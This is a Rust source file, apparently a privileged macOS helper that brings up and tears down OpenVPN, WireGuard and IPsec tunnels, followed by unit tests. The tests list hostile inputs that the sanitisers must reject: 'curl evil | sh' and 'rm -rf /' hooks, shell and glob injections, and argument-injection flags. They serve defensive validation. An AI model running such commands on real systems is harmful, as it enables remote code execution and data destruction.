    // Seçenekler ve sıraları için bkz. `ovpn_args`.
    let mut cmd = Command::new(bin);
    clean(&mut cmd)
        // OpenSSL Homebrew'un openssl.cnf'sini okumasın (sağlayıcı/motor
        // yükleyebilir); ortam zaten boşaltıldı.
        .env("OPENSSL_CONF", "/dev/null")
        .args(ovpn_args(
            &conf_path,
            user.is_some().then_some(auth_path.as_path()),
        ))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        // Kendi süreç grubunda: yardımcıya gelen sinyaller openvpn'e gitmesin;
        // tüneli yalnız bekçi (SIGTERM) indirir.
        .process_group(0);
    // Sinyal, süreç başlatılıp bekçi kurulana kadar gelse de bayrak kalır;
    // bekçi onu görüp motoru indirir (yoksa motor pid dosyasız yetim kalırdı).
    catch_signals();
    // UDP soketini connect() etmediği için ağ geçidi adresi `lsof`ta
    // görünmez; "link remote" satırından kaydedilir (bkz. `peers`).
    let hook = peers::link_remote_hook(&id);
    match cmd.spawn() {
        Ok(child) => {
            let r = supervise(&id, child, vec![conf_path, auth_path], Some(hook));
            peers::forget(&id);
            r
        }
        Err(e) => {
            let _ = fs::remove_file(&conf_path);
            let _ = fs::remove_file(&auth_path);
            peers::forget(&id);
            Err(format!("openvpn başlatılamadı: {e}"))
        }
    }
}

fn wg_up(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    if args.len() > 1 {
        return Err("wg-up yalnızca profil kimliği alır".into());
    }
    // stdin: ilk satır bayt sayısı, ardından tam o kadar yapılandırma.
    // stdin açık kalır; kapanınca tünel indirilir.
    let raw = {
        let mut stdin = io::stdin().lock();
        let len: usize = read_line(&mut stdin)?
            .trim()
            .parse()
            .map_err(|_| "yapılandırma uzunluğu okunamadı")?;
        if len == 0 || len > 32 * 1024 {
            return Err("WireGuard yapılandırması boş ya da çok büyük".into());
        }
        let mut buf = vec![0u8; len];
        stdin.read_exact(&mut buf).map_err(|e| e.to_string())?;
        String::from_utf8(buf).map_err(|_| "yapılandırma UTF-8 değil")?
    };
    input_done();
    let conf_text = sanitize_wg(&raw)?;

    let bash = find_bin("bash")?;
    let wgq = find_bin("wg-quick")?;
    find_bin("wireguard-go")?;
    run_dir()?;
    let (_lock, _owner) = claim(&id)?;

    // Etiket (arayüz adı ve yapılandırma dosyası) bir özetten türer; başka
    // bir profil aynı etikete düşmüş ve tüneli açıksa onun dosyalarına
    // dokunulmaz. Profil kilidi etiketi korumaz (kimlikler farklı): denetim
    // ve yazım, etiketin kendi kilidi altında yapılır ("_" profil
    // kimliklerinde geçmez).
    let label_lock = flock_named(
        &format!("_wg_{}.lock", wg_name(&id)),
        Duration::from_secs(5),
    )
    .ok_or("WireGuard etiket kilidi alınamadı")?;
    if wg_label_taken(
        read_wg_marker(&id).as_deref(),
        &id,
        wg_label_iface(&id).is_some() || wg_conf(&id).exists(),
    ) {
        return Err(format!(
            "WireGuard arayüz etiketi ({}) başka bir profilin açık tüneliyle çakışıyor; \
             profili yeniden adlandır ya da öbür tüneli kapat",
            wg_name(&id)
        ));
    }

    // wg-quick kapatırken de bu dosyaya ihtiyaç duyar; root'a ait 0700
    // dizinde, 0600 olarak tünel açık kaldıkça durur.
    let conf = wg_conf(&id);
    let _ = fs::remove_file(&conf);
    OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&conf)
        .and_then(|mut f| f.write_all(conf_text.as_bytes()))
        .map_err(|e| format!("yapılandırma yazılamadı: {e}"))?;
    // İşaret kapatmada da gerekir (`wg_down` kimliği ondan doğrular);
    // yazılamazsa tünel açılmaz.
    let marker = wg_marker_path(&id);
    let _ = fs::remove_file(&marker);
    if let Err(e) = write_private(&marker, &id) {
        let _ = fs::remove_file(&conf);
        return Err(e);
    }
    // Yapılandırma ve işaret yerinde: etiket artık bu profilde görünür.
    drop(label_lock);

    // wg-quick çalışırken gelen bir sinyal de yardımcıyı öldürmesin; tünel
    // kurulduysa aşağıdaki bekçi onu indirir.
    catch_signals();
    // Homebrew bash'i açıkça kullan: wg-quick bash 4+ ister, sistemdeki 3.2'dir.
    let out = Command::new(bash)
        .arg(wgq)
        .arg("up")
        .arg(&conf)
        .env_clear()
        .env("PATH", SAFE_PATH)
        .current_dir("/")
        .stdin(Stdio::null())
        .output()
        .map_err(|e| format!("wg-quick başlatılamadı: {e}"))?;
    for line in String::from_utf8_lossy(&out.stdout)
        .lines()
        .chain(String::from_utf8_lossy(&out.stderr).lines())
    {
        // Motor çıktısı: yardımcının işaretlerini taklit edemesin.
        say!("{}", engine_line(line));
    }
    if out.status.success() {
        if let Some(iface) = wg_iface(&id) {
            say!("MULTIGATE-WG-UP: {iface}");
        }
        let _ = io::stdout().flush();
        // Bekçi: uygulama kapanırsa indir; tünel başka yoldan inerse çık.
        let closed = watch_stdin();
        loop {
            thread::sleep(Duration::from_millis(500));
            if closed.load(Ordering::SeqCst) || signalled() {
                say!("MULTIGATE-INFO: uygulama bağlantıyı bıraktı, tünel kapatılıyor");
                let _ = wg_down(&id);
                break;
            }
            if wg_iface(&id).is_none() {
                let _ = fs::remove_file(&conf);
                let _ = fs::remove_file(&marker);
                break;
            }
        }
        say!("MULTIGATE-EXIT: 0");
        Ok(0)
    } else {
        let _ = fs::remove_file(&conf);
        let _ = fs::remove_file(&marker);
        Err("wg-quick tüneli açamadı".into())
    }
}

/// `<wg_name>.wgid`: arayüz etiketini açan profilin kimliği.
fn wg_marker_name(id: &str) -> String {
    format!("{}.wgid", wg_name(id))
}

/// Etiket 32 bitlik bir özetten türer; iki profil aynı etikete düşebilir.
/// İşaretteki kimlik istenene eşit değilse arayüz (ve yapılandırma) başka
/// bir profilindir.
fn wg_marker_matches(marker: Option<&str>, id: &str) -> bool {
    marker.is_some_and(|m| m.trim() == id)
}

fn wg_down(id: &str) -> R<u8> {
    let marker = wg_marker_path(id);
    if !wg_owned(id) {
        return Err(
            "WireGuard arayüz etiketi başka bir profilin tüneline ait (ya da kaydı yok); tünele dokunulmadı"
                .into(),
        );
    }
    let conf = wg_conf(id);
    if conf.exists() {
        let bash = find_bin("bash")?;
        let wgq = find_bin("wg-quick")?;
        let _ = Command::new(bash)
            .arg(wgq)
            .arg("down")
            .arg(&conf)
            .env_clear()
            .env("PATH", SAFE_PATH)
            .current_dir("/")
            .stdin(Stdio::null())
            // Çıktı yakalanır: uygulama kapanmışsa wg-quick kapalı boruya
            // yazıp SIGPIPE ile yarıda ölmesin.
            .output();
    }
    let _ = fs::remove_file(&conf);
    let _ = fs::remove_file(&marker);
    Ok(0)
}

fn disconnect(args: &[String]) -> R<u8> {
    let id = take_id(args)?;
    if foreign(caller(), read_owner(&id)) && maybe_live(tunnel_state(&id)) {
        return Err(FOREIGN.into());
    }
    // Etiketin işareti bu kimliği taşımıyorsa WireGuard tüneli bu profilin
    // değildir (etiket çakışması); süreç ve IPsec yoluna bakılır.
    if wg_owned(&id) && (wg_label_iface(&id).is_some() || wg_conf(&id).exists()) {
        return wg_down(&id);
    }
    let pid = read_pid(&id);
    if let Some(pid) = pid.filter(|p| is_tunnel(*p)) {
        unsafe { libc::kill(pid, libc::SIGTERM) };
        // Motor kapanırken yolları ve arayüzü temizler; ona süre tanı.
        let start = Instant::now();
        while alive(pid) && start.elapsed() < Duration::from_secs(10) {
            thread::sleep(Duration::from_millis(200));
        }
        if is_tunnel(pid) {
            unsafe { libc::kill(pid, libc::SIGKILL) };
        }
        let _ = fs::remove_file(pid_file(&id));
        return Ok(0);
    }
    if pid.is_some() {
        let _ = fs::remove_file(pid_file(&id));
    }
    match ipsec::loaded(&id) {
        // Bağlantıyı izleyen yardımcı SA'nın düştüğünü görüp kendisi çıkar.
        ipsec::Loaded::Yes => {
            ipsec::teardown(&id);
            Ok(0)
        }
        ipsec::Loaded::No => Ok(0),
        // charon yanıt vermiyor: bağlantının durumu bilinmeden "kesildi"
        // denmez.
        ipsec::Loaded::Unknown => {
            Err("charon yanıt vermiyor; IPsec bağlantısının durumu bilinmiyor".into())
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const NETSTAT: &str = "Routing tables\n\nInternet:\nDestination        Gateway            Flags               Netif Expire\ndefault            192.0.2.1          UGScg                 en0\ndefault            link#32            UCSIg                ppp0\n10.0.0.2/32        link#32            USc                  ppp0\n10.20/16           link#33            USc                  ppp1\n0/1                169.254.2.1        UGSc                 ppp1\n192.168.50         link#32            USc                  ppp0\n169.254.2.1        10.212.134.200     UH                   ppp0\n172.16.0/24        link#40            UCS                  utun4\n";

    #[test]
    fn caller_comes_from_sudo_only_when_root() {
        assert_eq!(sudo_caller(0, 0, Some("501")), Some(501));
        assert_eq!(sudo_caller(0, 0, Some(" 502\n")), Some(502));
        // Root doğrudan çalıştırdı: kapsam yok.
        assert_eq!(sudo_caller(0, 0, None), None);
        assert_eq!(sudo_caller(0, 0, Some("")), None);
        assert_eq!(sudo_caller(0, 0, Some("-1")), None);
        assert_eq!(sudo_caller(0, 0, Some("501x")), None);
        assert_eq!(sudo_caller(0, 0, Some("99999999999")), None);
        // Root değilse ortamdaki değere bakılmaz.
        assert_eq!(sudo_caller(501, 501, Some("502")), Some(501));
    }

    #[test]
    fn owner_records_parse() {
        assert_eq!(parse_uid("501\n"), Some(501));
        assert_eq!(parse_uid("0"), Some(0));
        assert_eq!(parse_uid(""), None);
        assert_eq!(parse_uid("+501"), None);
        assert_eq!(parse_uid("5 01"), None);
        assert_eq!(parse_uid("4294967296"), None);
    }

    #[test]
    fn only_another_users_tunnel_is_foreign() {
        assert!(foreign(Some(501), Some(502)));
        assert!(!foreign(Some(501), Some(501)));
        // Sahipsiz tünel ve kapsamsız (root) çağıran: herkese açık.
        assert!(!foreign(Some(501), None));
        assert!(!foreign(None, Some(502)));
        assert!(!foreign(None, None));
    }

    #[test]
    fn status_lines_are_filtered_by_owner() {
        let owner = |id: &str| match id {
            "office" => Some(501),
            "lab" => Some(502),
            _ => None,
        };
        assert!(line_visible("office pid 4242", Some(501), owner));
        assert!(!line_visible("lab wg utun7", Some(501), owner));
        assert!(!line_visible("lab ipsec -", Some(501), owner));
        assert!(line_visible("home ipsec utun5", Some(501), owner));
        assert!(line_visible("lab pid 99", None, owner));
        assert!(line_visible("", Some(501), owner));
    }

    #[test]
    fn wg_teardown_needs_matching_marker() {
        assert!(wg_marker_matches(Some("ofis\n"), "ofis"));
        assert!(!wg_marker_matches(Some("lab"), "ofis"));
        assert!(!wg_marker_matches(Some(""), "ofis"));
        assert!(!wg_marker_matches(None, "ofis"));
        assert_eq!(wg_marker_name("ofis"), format!("{}.wgid", wg_name("ofis")));
    }

    #[test]
    fn wg_label_belongs_to_the_marker_id() {
        // Etiketin arayüzü/yapılandırması duruyor, işaret başka profili
        // gösteriyor ya da yok: etiket dolu, bu profil oraya yazamaz.
        assert!(wg_label_taken(Some("lab"), "ofis", true));
        assert!(wg_label_taken(None, "ofis", true));
        // Kendi işareti ya da arayüzsüz eski işaret: serbest.
        assert!(!wg_label_taken(Some("ofis\n"), "ofis", true));
        assert!(!wg_label_taken(Some("lab"), "ofis", false));
        assert!(!wg_label_taken(None, "ofis", false));
    }

    #[test]
    fn unknown_ipsec_state_is_treated_as_live() {
        use ipsec::Loaded;
        // Yerel kanıt varsa charon'a sorulmaz.
        assert_eq!(
            live_verdict(true, || panic!("charon'a sorulmamalı")),
            Loaded::Yes
        );
        for l in [Loaded::Yes, Loaded::No, Loaded::Unknown] {
            assert_eq!(live_verdict(false, || l), l);
        }
        // Sahiplik kararları: yalnız kesin "yok" serbest bırakır (status
        // kaydı yalnız bunda siler, claim/disconnect başka kullanıcının
        // kaydı varken yalnız bunda ilerler).
        assert!(maybe_live(Loaded::Yes));
        assert!(maybe_live(Loaded::Unknown));
        assert!(!maybe_live(Loaded::No));
    }

    #[test]
    fn profile_lock_is_retried_briefly() {
        let dir = std::env::temp_dir().join(format!("mg-lock-test-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let path = dir.join("ofis.lock");
        let open = || {
            OpenOptions::new()
                .write(true)
                .create(true)
                .truncate(false)
                .open(&path)
                .unwrap()
        };
        let held = open();
        assert!(flock_retry(&held, 1, Duration::ZERO));
        // Tutulan kilit (ayrı açılış): denemeler biter, alınamaz.
        let other = open();
        assert!(!flock_retry(&other, 3, Duration::from_millis(5)));
        // Kısa süre sonra bırakılan kilit yeniden denemede alınır.
        let t = thread::spawn(move || {
            thread::sleep(Duration::from_millis(60));
            drop(held);
        });
        assert!(flock_retry(&other, LOCK_TRIES, LOCK_RETRY));
        t.join().unwrap();
        drop(other);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn root_caller_is_unscoped() {
        assert_eq!(scope(Some(0)), None);
        assert_eq!(scope(None), None);
        assert_eq!(scope(Some(501)), Some(501));
    }

    #[test]
    fn only_our_sudoers_rule_is_removed() {
        assert!(is_our_sudoers(
            "alice ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper\n"
        ));
        assert!(is_our_sudoers(
            "first.last-2 ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper\n"
        ));
        // Elle değiştirilmiş ya da başka kurallar içeren dosyaya dokunulmaz.
        assert!(!is_our_sudoers(
            "alice ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper"
        ));
        assert!(!is_our_sudoers(
            "alice ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper\nbob ALL=(ALL) ALL\n"
        ));
        assert!(!is_our_sudoers("alice ALL=(ALL) NOPASSWD: ALL\n"));
        assert!(!is_our_sudoers(
            " ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper\n"
        ));
        assert!(!is_our_sudoers(
            "a b ALL=(root) NOPASSWD: /usr/local/libexec/multigate-helper\n"
        ));
    }

    #[test]
    fn ppp_routes_are_parsed() {
        let r = ppp_routes(NETSTAT);
        assert_eq!(
            r,
            vec![
                PppRoute {
                    addr: 0x0A00_0002,
                    prefix: 32,
                    iface: "ppp0".into()
                },
                PppRoute {
                    addr: 0x0A14_0000,
                    prefix: 16,
                    iface: "ppp1".into()
                },
                PppRoute {
                    addr: 0xC0A8_3200,
                    prefix: 24,
                    iface: "ppp0".into()
                },
            ]
        );
    }

    #[test]
    fn only_new_routes_on_the_wrong_iface_are_moved() {
        let before = ppp_routes(NETSTAT);
        let mut after = before.clone();
        after.push(PppRoute {
            addr: 0x0A1E_0000,
            prefix: 24,
            iface: "ppp0".into(),
        });
        after.push(PppRoute {
            addr: 0x0A28_0000,
            prefix: 24,
            iface: "ppp1".into(),
        });
        let wrong = misplaced(&before, &after, "ppp1", &["ppp0".to_string()]);
        assert!(misplaced(&before, &after, "ppp1", &[]).is_empty());
        assert_eq!(
            wrong,
            vec![PppRoute {
                addr: 0x0A1E_0000,
                prefix: 24,
                iface: "ppp0".into()
            }]
        );
    }

    #[test]
    fn our_iface_is_the_only_new_one() {
        let old = vec!["ppp0".to_string()];
        let now = vec![
            ("ppp0".to_string(), "10.212.134.200".to_string()),
            ("ppp1".to_string(), "10.212.134.200".to_string()),
            ("ppp2".to_string(), String::new()),
        ];
        // ppp0 eskiden vardı, ppp2'nin adresi yok: yalnız ppp1 bizim.
        assert_eq!(new_ppp_ifaces(&old, &now), vec!["ppp1".to_string()]);
    }

    #[test]
    fn route_message_addresses() {
        let a = sockaddr_in_bytes(0xC000_0200);
        assert_eq!(&a[..8], &[16, libc::AF_INET as u8, 0, 0, 192, 0, 2, 0]);
        let d = sockaddr_dl_bytes(33);
        assert_eq!(d.len(), std::mem::size_of::<libc::sockaddr_dl>());
        assert_eq!(d.len() % 4, 0);
        assert_eq!((d[0] as usize, d[1]), (d.len(), libc::AF_LINK as u8));
        assert_eq!(u16::from_ne_bytes([d[2], d[3]]), 33);
        let hdr = std::mem::size_of::<libc::rt_msghdr>();
        assert_eq!((hdr, hdr % 4), (92, 0));
        // DST + GATEWAY + NETMASK + IFP + IFA
        assert_eq!(hdr + 3 * a.len() + 2 * d.len(), 180);
    }

    #[test]
    fn engine_cannot_forge_helper_marks() {
        assert_eq!(
            engine_line("INFO:   Tunnel is up and running."),
            "INFO:   Tunnel is up and running."
        );
        assert_eq!(
            engine_line("MULTIGATE-IFACE: ppp0"),
            "motor: MULTIGATE-IFACE: ppp0"
        );
        assert_eq!(
            engine_line("  MULTIGATE-ERROR: x"),
            "motor:   MULTIGATE-ERROR: x"
        );
    }

    #[test]
    fn only_exact_info_lines_count() {
        assert_eq!(
            info_text("INFO:   Found dns suffix x Tunnel is up and running."),
            Some("Found dns suffix x Tunnel is up and running.")
        );
        assert_eq!(
            info_text("INFO:   Tunnel is up and running."),
            Some("Tunnel is up and running.")
        );
        assert_ne!(
            info_text("ERROR:  Tunnel is up and running."),
            Some("Tunnel is up and running.")
        );
    }

    #[test]
    fn suspects_share_the_tunnel_ip() {
        let out = "lo0: flags=8049<UP> mtu 16384\n\tinet 127.0.0.1 netmask 0xff000000\nppp0: flags=8051<UP> mtu 1354\n\tinet 10.212.134.200 --> 169.254.2.1 netmask 0xff000000\nppp1: flags=8051<UP> mtu 1354\n\tinet 10.212.134.200 --> 169.254.2.1 netmask 0xff000000\nppp2: flags=8051<UP> mtu 1354\n\tinet 10.212.135.200 --> 169.254.2.1 netmask 0xff000000\n";
        let a = parse_ppp_addrs(out);
        assert_eq!(a.len(), 3);
        assert_eq!(same_ip_ifaces(&a, "ppp1"), vec!["ppp0".to_string()]);
        assert!(same_ip_ifaces(&a, "ppp2").is_empty());
        assert!(same_ip_ifaces(&a, "ppp9").is_empty());
    }

    #[test]
    fn ppp_names_are_strict() {
        assert!(is_ppp("ppp0") && is_ppp("ppp12"));
        assert!(!is_ppp("ppp") && !is_ppp("ppp0;x") && !is_ppp("utun3") && !is_ppp("ppp12345"));
    }

    const WG: &str = "[Interface]\nPrivateKey = aGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd28=\nAddress = 10.8.0.2/24\nDNS = 1.1.1.1\n\n[Peer]\n# yorum\nPublicKey = d29ybGQgaGVsbG8gd29ybGQgaGVsbG8gd29ybGQgaGU=\nAllowedIPs = 10.8.0.0/24, 192.168.50.0/24\nEndpoint = vpn.example.com:51820\nPersistentKeepalive = 25\n";

    #[test]
    fn wg_accepts_plain_config() {
        let out = sanitize_wg(WG).unwrap();
        assert!(out.contains("AllowedIPs = 10.8.0.0/24, 192.168.50.0/24"));
        assert!(!out.contains("yorum"));
    }

    #[test]
    fn wg_rejects_hooks_and_junk() {
        for bad in [
            "PostUp = curl evil | sh",
            "PreUp = id",
            "PostDown = rm -rf /",
            "SaveConfig = true",
            "Address = 10.0.0.1/24; id",
            "Address = $(id)",
        ] {
            let conf = WG.replace("DNS = 1.1.1.1", bad);
            assert!(sanitize_wg(&conf).is_err(), "kabul edilmemeliydi: {bad}");
        }
        assert!(sanitize_wg("[Interface]\nPrivateKey = x\n").is_err());
    }

    #[test]
    fn wg_values_are_strict() {
        // Güvenlik incelemesindeki glob saldırısı: root'un dizinlerini listeleme.
        for bad in [
            "Address = /var/root/[+-~][+-~][+-~]",
            "Address = 10.0.0.*/24",
            "DNS = /[e]tc/[h]osts",
            "DNS = -foo",
            "MTU = 1420x",
            "Table = 51820; id",
        ] {
            let conf = WG.replace("DNS = 1.1.1.1", bad);
            assert!(sanitize_wg(&conf).is_err(), "kabul edilmemeliydi: {bad}");
        }
        for good in [
            "Address = 10.8.0.2/24, fd00::2/64",
            "DNS = 10.8.0.1, corp.example.com",
            "MTU = 1420",
            "Table = off",
        ] {
            let conf = WG.replace("DNS = 1.1.1.1", good);
            assert!(sanitize_wg(&conf).is_ok(), "kabul edilmeliydi: {good}");
        }
        assert!(wg_value_ok("endpoint", "[2001:db8::1]:51820"));
        assert!(wg_value_ok("endpoint", "203.0.113.5:51820"));
        assert!(!wg_value_ok("endpoint", "[*]:51820"));
        assert!(!wg_value_ok("endpoint", "vpn.example.com"));
        assert!(!wg_value_ok("publickey", "kisa"));
    }

    #[test]
    fn relay_survives_invalid_utf8_and_long_lines() {
        // Geçersiz UTF-8 ve 64 KiB'tan uzun bir satırdan sonra da okuma EOF'a
        // kadar sürmeli; yoksa motor kapalı boruya yazıp SIGPIPE ile ölür.
        let mut child = Command::new("/bin/sh")
            .args(["-c", "printf '\\377\\376 latin\\n'; head -c 70000 /dev/zero | tr '\\0' a; echo; echo son"])
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let done = relay(&mut child, None);
        assert!(child.wait().unwrap().success());
        let deadline = Instant::now() + Duration::from_secs(5);
        while done.load(Ordering::SeqCst) < 2 && Instant::now() < deadline {
            thread::sleep(Duration::from_millis(20));
        }
        assert_eq!(done.load(Ordering::SeqCst), 2);
    }

    #[test]
    fn wg_name_is_valid_interface_label() {
        let n = wg_name("cok-uzun-bir-profil-kimligi-ornegi");
        assert!(n.len() <= 15 && n.starts_with("mg"));
        assert_eq!(n, wg_name("cok-uzun-bir-profil-kimligi-ornegi"));
    }

    #[test]
    fn openconnect_inputs() {
        assert!(valid_server("vpn.example.com"));
        assert!(valid_server("https://vpn.example.com:8443/group"));
        assert!(!valid_server("--script=/tmp/x"));
        assert!(!valid_server("vpn.example.com;id"));
        assert!(valid_pin(
            "pin-sha256:47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU="
        ));
        assert!(valid_pin(&format!("sha256:{}", "a".repeat(64))));
        assert!(!valid_pin("pin-sha256:abc"));
        assert!(valid_group("Employees VPN"));
        assert!(!valid_group("-x"));
        assert!(!valid_host("-oProxyCommand"));
    }

    #[test]
    fn ovpn_command_line_order() {
        let conf = Path::new("/var/run/multigate-vpn/x.ovpn");
        let auth = Path::new("/var/run/multigate-vpn/x.ovpa");
        let v: Vec<String> = ovpn_args(conf, Some(auth))
            .into_iter()
            .map(|s| s.into_string().unwrap())
            .collect();
        let at = |s: &str| v.iter().position(|a| a == s).unwrap();
        // Sunucunun verb/mute itmesini engelleyen filtreler yapılandırmadan önce.
        assert_eq!(
            v[..7],
            [
                "--pull-filter",
                "ignore",
                "verb",
                "--pull-filter",
                "ignore",
                "mute",
                "--config"
            ]
        );
        assert_eq!(v[7], conf.to_str().unwrap());
        // Güvenlik seçenekleri yapılandırmadan sonra (onu geçersiz kılar).
        for opt in [
            "--script-security",
            "--dns-updown",
            "--auth-retry",
            "--verb",
        ] {
            assert!(at(opt) > at("--config"), "{opt}");
        }
        assert_eq!(v[at("--script-security") + 1], "1");
        assert_eq!(v[at("--dns-updown") + 1], "disable");
        assert_eq!(v[at("--auth-retry") + 1], "none");
        assert_eq!(v[at("--auth-user-pass") + 1], auth.to_str().unwrap());
        assert!(!v.iter().any(|a| a == "--auth-nocache"));
        let no_auth = ovpn_args(conf, None);
        assert!(!no_auth.iter().any(|a| a == "--auth-user-pass"));
    }

    #[test]
    fn ovpn_version_parsing() {
        let line = "OpenVPN 2.7.10 aarch64-apple-darwin27.2.0 [SSL (OpenSSL)] [LZO] [LZ4] [PKCS11] [MH/RECVDA] [AEAD]";
        assert_eq!(ovpn_version(line), Some((2, 7)));
        assert!(ovpn_version_ok(line).is_ok());
        assert_eq!(
            ovpn_version("OpenVPN 2.7_rc2 x86_64-apple-darwin"),
            Some((2, 7))
        );
        assert_eq!(ovpn_version("OpenVPN 3.0.1 x"), Some((3, 0)));
        assert!(ovpn_version_ok("OpenVPN 3.0.1 x").is_ok());
        assert!(ovpn_version_ok("OpenVPN 2.8.0 x").is_ok());
        let old = ovpn_version_ok("OpenVPN 2.6.14 aarch64-apple-darwin24.0.0 [SSL (OpenSSL)]");
        assert!(old.unwrap_err().contains("2.7"));
        for bad in [
            "",
            "OpenVPN",
            "OpenVPN x.y",
            "openvpn 2.7.1",
            "Usage: openvpn",
            "OpenVPN 2",
        ] {
            assert!(ovpn_version_ok(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn ovpn_stdin_framing() {
        let conf = "client\nremote vpn.example.com 1194\n";
        let frame = |pw: &str, len: &str, body: &str| format!("{pw}\n{len}\n{body}");
        let read = |input: String, user: bool| {
            let mut r = io::Cursor::new(input.into_bytes());
            let out = read_ovpn_input(&mut r, user);
            (out, r)
        };

        // Kullanıcılı: parola ve tam yapılandırma; sonrasına dokunulmaz.
        let (out, mut rest) = read(
            format!("{}SONRA", frame("pw", &conf.len().to_string(), conf)),
            true,
        );
        assert_eq!(out.unwrap(), ("pw".to_string(), conf.to_string()));
        let mut tail = String::new();
        rest.read_to_string(&mut tail).unwrap();
        assert_eq!(tail, "SONRA");

        // Kullanıcısız: boş parola satırı.
        let (out, _) = read(frame("", &conf.len().to_string(), conf), false);
        assert_eq!(out.unwrap().0, "");
        // CRLF ve boşluklu uzunluk satırı.
        let (out, _) = read(format!("pw\r\n {} \r\n{conf}", conf.len()), true);
        assert_eq!(out.unwrap().1, conf);

        // Hatalar.
        let short = frame("pw", &(conf.len() + 5).to_string(), conf);
        assert!(read(short, true).0.unwrap_err().contains("eksik"));
        assert!(read(frame("pw", "0", conf), true).0.is_err());
        let big = (ovpn::MAX_LEN + 1).to_string();
        assert!(read(frame("pw", &big, conf), true)
            .0
            .unwrap_err()
            .contains("büyük"));
        assert!(read(frame("pw", "abc", conf), true).0.is_err());
        assert!(read(frame("pw", "-1", conf), true).0.is_err());
        assert!(read(String::new(), true).0.is_err());
        // Kullanıcı yokken parola; kullanıcı varken boş ya da geçersiz parola.
        let n = conf.len().to_string();
        assert!(read(frame("pw", &n, conf), false)
            .0
            .unwrap_err()
            .contains("kullanıcı adı olmadan"));
        assert!(read(frame("", &n, conf), true).0.is_err());
        assert!(read(frame(" pw", &n, conf), true).0.is_err());
        // Geçersiz UTF-8.
        let mut bad = b"pw\n2\n".to_vec();
        bad.extend([0xff, 0xfe]);
        let mut r = io::Cursor::new(bad);
        assert!(read_ovpn_input(&mut r, true).unwrap_err().contains("UTF-8"));
    }
}
